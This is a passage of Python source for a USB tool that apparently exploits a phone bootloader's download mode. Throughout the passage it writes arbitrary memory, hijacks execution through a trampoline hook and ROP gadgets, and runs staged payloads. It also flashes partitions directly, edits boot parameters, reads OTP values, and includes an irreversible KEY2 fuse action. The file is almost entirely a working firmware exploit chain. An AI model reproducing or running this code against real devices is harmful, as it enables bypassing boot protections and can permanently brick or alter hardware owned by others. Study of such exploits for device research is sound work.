        self.reset_cursor()
        print("[multi] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[multi] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(12)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[multi] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[multi] device reset -> flash payload executed")
            return 0


    def stage_matched_bytes(self, cursor, addr, data, maxreq=0x1AF0000):
        """Stage ``data`` at ``addr`` as one or more budget-sized requests.

        ``block=0x100000`` (1 MiB) is required here: the split_matched budget
        rule (L + 4*ceil(L/1MiB) <= ceil(L/1MiB)*1MiB) assumes 1 MiB stored
        blocks.  The write_matched default (0x80000) doubles the piece count
        and blows the 30 MiB budget guard (section 42 / stage_bundle).
        """
        parts = split_matched(data, maxreq)
        done = 0
        for k, part in enumerate(parts):
            print(f"[matched] request {k + 1}/{len(parts)} ({len(part):#x} bytes)",
                  flush=True)
            cursor = self.write_matched(cursor, addr + done, part, block=0x100000)
            done += len(part)
            print(f"[matched]   -> cursor {cursor:#x}", flush=True)
        return cursor

    def stage_bundle(self, path, maxreq, base=0xC5300000):
        """Stage a large bundle as N independent write_matched requests.

        The data is split into <= maxreq pieces; each piece is one
        102/6+102/7 pair with its own budget (< 30 MiB) and continues the
        session cursor, so the pieces land contiguously at base.  A checksum
        payload then FNV-hashes every 0x80000 chunk plus buffer-B probes and
        writes the results to 0xe0000000.
        """
        data = open(path, "rb").read()
        n = (len(data) + 0x7FFFF) // 0x80000
        payload = open("payload_verifybundle.bin", "rb").read()

        BASIS, PRIME = 0xCBF29CE484222325, 0x100000001B3
        def fnv(b):
            h = BASIS
            for x in b:
                h = ((h ^ x) * PRIME) & 0xFFFFFFFFFFFFFFFF
            return h
        exp = [fnv(data[i*0x80000:(i+1)*0x80000]) for i in range(n)]
        with open("/tmp/opencode/chunkhash_expected.txt", "w") as f:
            for i, h in enumerate(exp):
                f.write(f"{i} {h:016x}\n")
        open("/tmp/opencode/chunkhash_data.bin", "wb").write(data)
        def fits(ln):
            pieces = (ln + 0xFFFFF) // 0x100000
            return ln + 4 * pieces <= pieces * 0x100000

        parts, off = [], 0
        while off < len(data):
            ln = min(maxreq, len(data) - off)
            while ln > 0 and not fits(ln):
                ln -= 0x1000
            if ln <= 0:
                raise SystemExit(f"cannot fit a request at offset {off:#x}")
            parts.append(data[off:off + ln])
            off += ln
        print(f"[bundle] {len(data):#x} bytes in {len(parts)} requests "
              f"(<= {maxreq:#x} each), {n} chunks of 0x80000", flush=True)

        ctx_addr, loader_addr, stack_addr = 0xE0000000, 0xE0001000, 0xE0100000
        ctx = bytearray(0x110)
        for o, v in ((0xF0, loader_addr), (0xF8, stack_addr),
                     (0x100, MMU_DISABLE), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, o, v)
        head = bytes(ctx) + bytes(loader_addr - ctx_addr - len(ctx)) + payload

        self.enter_compressed()
        cur, off = 0, 0
        for k, part in enumerate(parts):
            print(f"[bundle] request {k+1}/{len(parts)} ({len(part):#x} bytes)", flush=True)
            cur = self.write_matched(cur, base + off, part, block=0x100000)
            off += len(part)
            print(f"[bundle]   -> cursor {cur:#x}", flush=True)

        cur = self.write_mem(cur, ctx_addr, head)
        cur = self.write_mem(cur, stack_addr, struct.pack("<QQQQ", 0, RESET_STUB, 0, 0))
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[bundle] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[bundle] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(12)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[bundle] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[bundle] device reset -> checksum payload executed")
            return 0

    def blswrite(self, image="testpattern2.bin", sector=0x1000):
        """Call blk_bwrite straight from the MMU-off payload (no gadget).

        If this works, fuse + flash can run in a single MMU-off session.
        """
        data = open(image, "rb").read()
        return self.run_loader("payload_blswrite.bin", data, 0xC5300000)

    def run_v3(self, path, entry_off=4):
        """Run a payload from the executable V3 download slot with the MMU on.

        The last compressed transfer leaves [4-byte stored-block header][payload]
        at in_base (0x890010000), so the code starts at in_base+4.  The chain is
        triggered from the HOOK2 path so no further transfer overwrites it.
        """
        payload = open(path, "rb").read()
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        entry = 0x890010000 + entry_off
        ctx = bytearray(0x110)
        for o, v in ((0xF0, 0), (0xF8, stack_addr), (0x100, entry),
                     (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, o, v)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)
        self.enter_compressed()
        cur = 0
        cur = self.write_mem(cur, ctx_addr, bytes(ctx))
        cur = self.write_mem(cur, stack_addr, stack)
        cur = self.write_mem(cur, HOOK2, struct.pack("<Q", CONTEXT_RESTORE))
        cur = self.write_mem(cur, SESSION_DEST_HI, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print(f"[v3] stage {path} {len(payload)} bytes, entry {entry:#x}", flush=True)
        self.write_mem(0, 0xC5000000, payload)
        print("[v3] trigger cmd 101/9", flush=True)
        try:
            self.d.out(pkt(101, 9))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[v3] trigger ended: {type(e).__name__}")
        time.sleep(8)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[v3] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[v3] device reset -> payload executed")
            return 0

    def flash_write(self, path, sector, size=None):
        """Write a local image to a partition via blk_bwrite with the MMU on.

        Chain: CONTEXT_RESTORE -> eret to gadget `mov x0,x8 ; br x4` ->
        blk_bwrite(buf=x8, lun=x1, offset=x2 sectors, count=x3 bytes).
        `sector` is in 512-byte units; `size` is in bytes (defaults to the
        image length rounded up to 512).
        """
        data = open(path, "rb").read()
        if size is None:
            size = (len(data) + 0x1FF) & ~0x1FF
        data = data + bytes(size - len(data))
        addr = 0xC5300000
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        self.enter_compressed()
        cur = 0
        step = 0xFF000
        for off in range(0, len(data), step):
            chunk = data[off:off + step]
            print(f"[flash] stage {off:#x}+{len(chunk):#x} at {addr + off:#x}", flush=True)
            cur = self.write_mem(cur, addr + off, chunk)
        ctx = bytearray(0x110)
        for o, v in ((0x08, 0), (0x10, sector), (0x18, size), (0x20, 0xF48474F0),
                     (0x40, addr), (0xF0, RESET_STUB), (0xF8, stack_addr),
                     (0x100, GADGET_X4), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, o, v)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)
        print(f"[flash] {path}: sector {sector:#x} count {size:#x}", flush=True)
        cur = self.write_mem(cur, ctx_addr, bytes(ctx))
        cur = self.write_mem(cur, stack_addr, stack)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[flash] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[flash] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(10)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[flash] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[flash] device reset -> blk_bwrite attempted")
            return 0

    def run_mmu(self, path):
        """Run a staged payload at OUT_BASE with the MMU on.

        Chain: CONTEXT_RESTORE -> eret to clean_dcache (x30 = payload) ->
        clean_dcache returns to the payload.  Cleans the D-cache first so the
        freshly decompressed code is visible to instruction fetch.
        """
        payload = open(path, "rb").read()
        code_addr = 0xC5000000
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        ctx = bytearray(0x110)
        for off, val in ((0xF0, code_addr), (0xF8, stack_addr),
                         (0x100, CLEAN_DCACHE), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, off, val)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)
        self.enter_compressed()
        print(f"[mmu] stage {path} {len(payload)} bytes at {code_addr:#x}", flush=True)
        cur = self.write_mem(0, code_addr, payload)
        cur = self.write_mem(cur, ctx_addr, bytes(ctx))
        cur = self.write_mem(cur, stack_addr, stack)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[mmu] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[mmu] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(6)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[mmu] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[mmu] device reset -> payload attempted")
            return 0

    def blocktest(self):
        """Safe read-only test of blk_bread with byte offsets."""
        image = open("m35_bl_full/uh.bin", "rb").read()
        return self.run_loader("payload_readtest.bin", image, 0xC5300000)

    def memtest(self):
        """Prove the memcpy gadget chain: copy 8 bytes within DRAM and reset."""
        src_addr = 0xC5300000
        dst_addr = 0xE0000200
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        self.enter_compressed()
        ctx = bytearray(0x110)
        for off, val in ((0x08, src_addr), (0x10, 8), (0x20, FUN_MEMCPY),
                         (0x40, dst_addr), (0xF0, RESET_STUB), (0xF8, stack_addr),
                         (0x100, GADGET_X4), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, off, val)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)
        cur = 0
        cur = self.write_mem(cur, src_addr, b"ABCDEFGH")
        cur = self.write_mem(cur, ctx_addr, bytes(ctx))
        cur = self.write_mem(cur, stack_addr, stack)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[memtest] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[memtest] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(4)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[memtest] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[memtest] device reset -> memcpy attempted")
            return 0

    def flashup(self):
        """Flash the stock UP_PARAM image via LK blk_bwrite from a loader copied
        into the executable V3 slot. Safe/reversible validation of the flash
        path; result code is left at 0xe1000200."""
        up = open("m35_bl_full/uh.bin", "rb").read()
        loader = open("payload_flashtest.bin", "rb").read()
        src_addr = 0xC5300000
        loader_addr = 0xC5400000
        code_addr = 0x880010100
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        self.enter_compressed()
        print(f"[flashup] stage uh {len(up):#x} at {src_addr:#x} code {code_addr:#x}", flush=True)
        cur = self.write_mem(0, src_addr, up)
        print(f"[flashup] stage loader {len(loader):#x} at {loader_addr:#x}", flush=True)
        cur = self.write_mem(cur, loader_addr, loader)

        ctx = bytearray(0x110)
        for off, val in ((0x08, loader_addr), (0x10, len(loader)), (0x20, FUN_MEMCPY),
                         (0x40, code_addr), (0xF0, code_addr), (0xF8, stack_addr),
                         (0x100, GADGET_X4), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, off, val)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)
        print(f"[flashup] stage ctx/stack", flush=True)
        cur = self.write_mem(cur, ctx_addr, bytes(ctx))
        cur = self.write_mem(cur, stack_addr, stack)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[flashup] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[flashup] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(5)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[flashup] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[flashup] device reset -> flash/verify attempted")
            return 0

    def otpread(self, out_addr=0xE1000100):
        """Call LK's ENABLE_MODEL_ID read wrapper (SMC 0xC2001014/0x113) with the
        MMU on and LK's own context. Pre-fills the output with 0xdeadbeef so a
        successful read is distinguishable."""
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        gadget = 0xF482711C
        ctx = bytearray(0x110)
        for off, val in ((0x08, 0), (0x10, FUN_MODELID_READ), (0x18, 0),
                         (0x40, out_addr), (0xF8, stack_addr),
                         (0x100, gadget), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, off, val)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)

        self.enter_compressed()
        cur = 0
        for addr, data in ((ctx_addr, bytes(ctx)), (stack_addr, stack)):
            print(f"[otpread] stage {addr:#x} ({len(data)} bytes)", flush=True)
            cur = self.write_mem(cur, addr, data)
        print(f"[otpread] prefill {out_addr:#x} = 0xdeadbeef", flush=True)
        cur = self.write_mem(cur, out_addr, struct.pack("<Q", 0xDEADBEEF))
        print(f"[otpread] reply ptr -> {ctx_addr:#x}", flush=True)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()
        print("[otpread] arm hook1", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[otpread] arming ended: {type(e).__name__}")
        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(4)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[otpread] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[otpread] device reset -> read attempted")
            return 0

    def setparam(self, item, value):
        """Call param_set(item, value, save=1) via the proven hook1 path.

        CONTEXT_RESTORE forces x0=-1, so eret to a `mov x0,x8 ; ... ; br x2`
        gadget with x8=item, x2=param_set, x1=value, x3=1. hook1's reply writes
        op/ret into the frame's first 8 bytes, which is harmless because x0 is
        taken from x8, and x1 starts at offset 8.
        """
        ctx_addr = 0xE0000000
        stack_addr = 0xE0100000
        gadget = 0xF482711C
        ctx = bytearray(0x110)
        for off, val in ((0x08, value), (0x10, FUN_PARAM_SET), (0x18, 1),
                         (0x40, item), (0xF8, stack_addr),
                         (0x100, gadget), (0x108, SPSR_EL1H_MASKED)):
            struct.pack_into("<Q", ctx, off, val)
        stack = struct.pack("<QQQQ", 0, RESET_STUB, 0, 0)

        self.enter_compressed()
        cur = 0
        for addr, data in ((ctx_addr, bytes(ctx)), (stack_addr, stack)):
            print(f"[setparam] stage {addr:#x} ({len(data)} bytes)", flush=True)
            cur = self.write_mem(cur, addr, data)

        print(f"[setparam] reply ptr -> {ctx_addr:#x}", flush=True)
        self.write_mem(cur, REPLY_PTR, struct.pack("<Q", ctx_addr)[:6])
        self.reset_cursor()

        cur = 0
        for addr, data in ((0xF4C75698, b"\x01"),
                           (0xF4C758C4, struct.pack("<I", 0))):
            print(f"[setparam] stage {addr:#x} ({len(data)} bytes)", flush=True)
            cur = self.write_mem(cur, addr, data)
        self.reset_cursor()

        print(f"[setparam] arm hook1 -> CONTEXT_RESTORE (fires chain)", flush=True)
        try:
            self.write_mem(0, TX_TRAMPOLINE, struct.pack("<Q", CONTEXT_RESTORE))
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[setparam] arming reply ended: {type(e).__name__}")

        time.sleep(2)
        try:
            self.cmd(101, 9, timeout=5000)
        except (usb.core.USBError, RuntimeError):
            pass
        time.sleep(4)
        try:
            self.cmd(100, 0, timeout=5000)
            print("[setparam] device still answering -> chain did not take")
            return 1
        except (usb.core.USBError, RuntimeError):
            print("[setparam] device reset -> save attempted")
            return 0

    def clearflag(self):
        return self.setparam(4, 0)

    def dumppit(self, out="device.pit"):
        open(out, "wb").write(self.pit)
        print(f"[dumppit] wrote {out} ({len(self.pit)} bytes, {self.part_count()} entries)")
        return 0

    def close_session(self):
        """Send op 103 sub 0: process_rqt_close / DOWNLOAD_COMPLETE.

        On success LK clears PARAM item 4 (the download-mode flag), sets item 5
        to 3, saves the param file to flash and replies 0x67.
        WARNING: this success path then executes memset(0xce800000, 0, 0x7e00000)
        (126 MiB) and memset(0xc5000000, 0, 0x4c00000) (76 MiB), wiping staged
        memory in DRAM. The success path is gated on ubfx(w0, #4, #8) of PARAM
        item 4: if bits 4-11 are non-zero (0x641 -> 0x64) it returns a NAK and
        does not wipe. Never call this before a fuse: it clears item 4.
        """
        print("[close] sending op 103 sub 0 (DOWNLOAD_COMPLETE)", flush=True)
        try:
            ret = self.cmd(103, 0, timeout=60000)
            print(f"[close] reply ret={ret:#x}")
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[close] no clean reply: {type(e).__name__}")
        return 0

    def reboot_normal(self):
        """Send op 103 sub 1: ODIN_RESET.

        Sends the 0x67 reply and calls _sys_restart('N', 'ODIN_RESET', 'null').
        This is a normal warm reboot: _sys_restart only writes INFORM3
        (0x1186080c = 0x12345601) when the reason is 'download', so this path
        does NOT re-enter Download Mode. It performs NO memset, so it does not
        wipe staged DRAM by itself, but the reboot ends the session.
        """
        print("[reboot] sending op 103 sub 1 (ODIN_RESET)", flush=True)
        try:
            ret = self.cmd(103, 1, timeout=5000)
            print(f"[reboot] reply ret={ret:#x}")
        except (usb.core.USBError, RuntimeError) as e:
            print(f"[reboot] reset triggered ({type(e).__name__})")
        return 0

    def selftest(self):
        """One session: marker write, marker read back, then read LK text."""
        m1 = b"M35DLX1!"
        m2 = b"M35DLX2!"
        a1 = OUT_BASE + 0x1000
        a2 = OUT_BASE + 0x1800

        print(f"[1/3] enter compressed session", flush=True)
        self.enter_compressed()

        print(f"[2/3] write {m1!r} -> {a1:#x}, {m2!r} -> {a2:#x}", flush=True)
        cur = self.write_mem(0, a1, m1)
        cur = self.write_mem(cur, a2, m2)

        print(f"      point PIT at {OUT_BASE:#x}", flush=True)
        cur = self.write_mem(cur, PIT_PTR, struct.pack("<Q", OUT_BASE)[:6])
        self.reset_cursor()
        time.sleep(3)
        self.write_mem(0, COMMAND_MODE, struct.pack("<I", 1))
        time.sleep(2.5)

        blob = self.read_window(OUT_BASE, 0x2000)
        print(f"[ok] read back {len(blob)} bytes from {OUT_BASE:#x}")
        nz = [i for i in range(0, len(blob), 64) if any(blob[i:i + 64])]
        if nz:
            print("  non-zero 64B blocks: " +
                  " ".join(f"+{i:#06x}" for i in nz[:24]) +
                  (f" ... ({len(nz)} total)" if len(nz) > 24 else ""))
        else:
            print("  window is all zero")
        for name, m, want in (("M1", m1, a1), ("M2", m2, a2)):
            off = blob.find(m)
            if off < 0:
                print(f"  {name}: NOT FOUND (expected at +{want-OUT_BASE:#x})")
            else:
                got = OUT_BASE + off
                print(f"  {name}: found at {got:#x} (expected {want:#x}) "
                      f"{'OK' if got == want else 'OFFSET MISMATCH'}")

        print("[3/3] validate read primitive against LK text", flush=True)
        try:
            lk = open("../sboot.bin", "rb").read()[0xF1000:0xF1000 + 0x80]
        except OSError:
            lk = None
        self.reset_cursor()
        self.write_mem(0, PIT_PTR, struct.pack("<Q", 0xF4800000)[:6])
        self.reset_cursor()
        time.sleep(3)
        got = self.read_window(0xF4800000, 0x80)
        print(f"  device: {got[:32].hex()}")
        if lk is not None:
            print(f"  file  : {lk[:32].hex()}")
            print(f"  {'MATCH' if got == lk else 'MISMATCH'}")
        return 0



def open_session(trace, attempts=12, delay=5):
    """The bootloader serves one LOKE session per download-mode boot; a
    previously consumed session makes the handshake time out. Retry until the
    device re-arms, but never write anything before a handshake succeeds."""
    for k in range(attempts):
        s = None
        try:
            s = Session(trace)
            s.handshake()
            return s
        except usb.core.USBError:
            if s is not None:
                try:
                    usb.util.dispose_resources(s.d.dev)
                except Exception:
                    pass
            print(f"[!] no free download session (attempt {k+1}/{attempts}), "
                  f"waiting {delay}s", flush=True)
            time.sleep(delay)
    raise SystemExit("could not open a download-mode session")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("action", choices=["probe", "read", "scratch", "selftest", "close", "clearflag", "dumpparam", "setparam", "calltest", "dumppit", "otpread", "paramviax4", "checkstage", "blocktest", "loader", "mmu", "v3", "blswrite", "multiflash", "stagecheck", "stagebig", "stagehigh", "hook2test", "bulkmatched", "matchedstage", "scalestage", "v3map", "stagebundle", "bulkflash", "flashwrite", "fuse", "memtest", "flashup", "boot"])
    ap.add_argument("args", nargs="*")
    ap.add_argument("--scratch-part", default="UL_KEYS")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("--irreversible", action="store_true", help="required for the KEY2 fuse")
    ap.add_argument("--trace", action="store_true")
    a = ap.parse_args()

    s = open_session(a.trace)
    s.scratch = s.part(a.scratch_part.encode())
    s.invoke = s.scratch
    print(f"[ok] scratch={a.scratch_part} dev={s.scratch[0]} id={s.scratch[1]}")

    if a.action == "probe":
        print("[probe] no writes performed")
        return 0

    if not a.yes:
        raise SystemExit(f"{a.action}: refusing to write without --yes")

    if a.action == "checkstage":
        return s.checkstage()

    if a.action == "paramviax4":
        return s.paramviax4()

    if a.action == "blocktest":
        return s.blocktest()

    if a.action == "loader":
        return s.run_loader(a.args[0] if a.args else "payload_readtest.bin")

    if a.action == "fuse":
        if not a.irreversible:
            print("[fuse] refusing: KEY2 fusing is irreversible, pass --irreversible")
            return 2
        return s.run_loader("payload_fuse.bin")

    if a.action == "bulkflash":
        specs = [(a.args[i], int(a.args[i + 1], 0)) for i in range(0, len(a.args), 2)]
        return s.bulk_flash(specs)

    if a.action == "bulkmatched":
        specs = [(a.args[i], int(a.args[i + 1], 0)) for i in range(0, len(a.args), 2)]
        return s.multi_flash(specs, matched=True, writeonly=True)

    if a.action == "stagebundle":
        path = a.args[0]
        split = int(a.args[1], 0)
        base = int(a.args[2], 0) if len(a.args) > 2 else 0xC5300000
        return s.stage_bundle(path, split, base)

    if a.action == "v3map":
        specs = [(a.args[i], int(a.args[i + 1], 0)) for i in range(0, len(a.args), 2)]
        return s.multi_flash(specs, matched=True, v3map=True)

    if a.action == "scalestage":
        specs = [(a.args[i], int(a.args[i + 1], 0)) for i in range(0, len(a.args), 2)]
        return s.multi_flash(specs, matched=True, scale=True)

    if a.action == "matchedstage":
        specs = [(a.args[i], int(a.args[i + 1], 0)) for i in range(0, len(a.args), 2)]
        return s.multi_flash(specs, matched=True, dry=True)

    if a.action == "hook2test":
        return s.hook2test()

    if a.action == "stagehigh":
        return s.stage_big_high(a.args[0] if a.args else "test4m.bin")

    if a.action == "stagebig":
        return s.stage_big(a.args[0] if a.args else "test4m.bin")

    if a.action in ("multiflash", "stagecheck"):
        specs = [(a.args[i], int(a.args[i + 1], 0)) for i in range(0, len(a.args), 2)]
        return s.multi_flash(specs, dry=(a.action == "stagecheck"))

    if a.action == "blswrite":
        return s.blswrite(a.args[0] if a.args else "testpattern2.bin")

    if a.action == "v3":
        return s.run_v3(a.args[0] if a.args else "payload_v3test.bin")

    if a.action == "flashwrite":
        path = a.args[0]
        sector = int(a.args[1], 0)
        size = int(a.args[2], 0) if len(a.args) > 2 else None
        return s.flash_write(path, sector, size)

    if a.action == "mmu":
        return s.run_mmu(a.args[0] if a.args else "payload_mmutest.bin")

    if a.action == "memtest":
        return s.memtest()

    if a.action == "flashup":
        return s.flashup()

    if a.action == "otpread":
        return s.otpread()

    if a.action == "dumppit":
        return s.dumppit()

    if a.action == "calltest":
        return s.calltest()

    if a.action == "setparam":
        item = int(a.args[0], 0)
        value = int(a.args[1], 0)
        return s.setparam(item, value)

    if a.action == "dumpparam":
        return s.dumpparam()

    if a.action == "clearflag":
        return s.clearflag()

    if a.action == "close":
        return s.close_session()

    if a.action == "reboot":
        return s.reboot_normal()

    if a.action == "selftest":
        return s.selftest()

    if a.action == "read":
        addr = int(a.args[0], 0)
        n = int(a.args[1], 0)
        print(f"[read] {addr:#x} +{n}")
        print(s.read_mem(addr, n).hex())
        return 0

    if a.action == "scratch":
        marker = b"M35DLXEC!"
        addr = OUT_BASE + 0x1000
        print(f"[scratch] write {marker!r} -> {addr:#x}")
        s.enter_compressed()
        s.write_mem(0, addr, marker)
        time.sleep(1)
        got = s.read_mem(addr, len(marker))
        print(f"[scratch] read back {got!r}  {'OK' if got == marker else 'MISMATCH'}")
        return 0 if got == marker else 1

    if a.action == "boot":
        path = a.args[0] if a.args else "payload_reset_m35.bin"
        spsr = int(a.args[1], 0) if len(a.args) > 1 else SPSR_EL1H_MASKED
        payload = open(path, "rb").read()
        print(f"[boot] payload {path} ({len(payload)} bytes) spsr={spsr:#x}")
        return s.boot_payload(payload, spsr=spsr)

    raise SystemExit("unknown action")


if __name__ == "__main__":
    sys.exit(main())
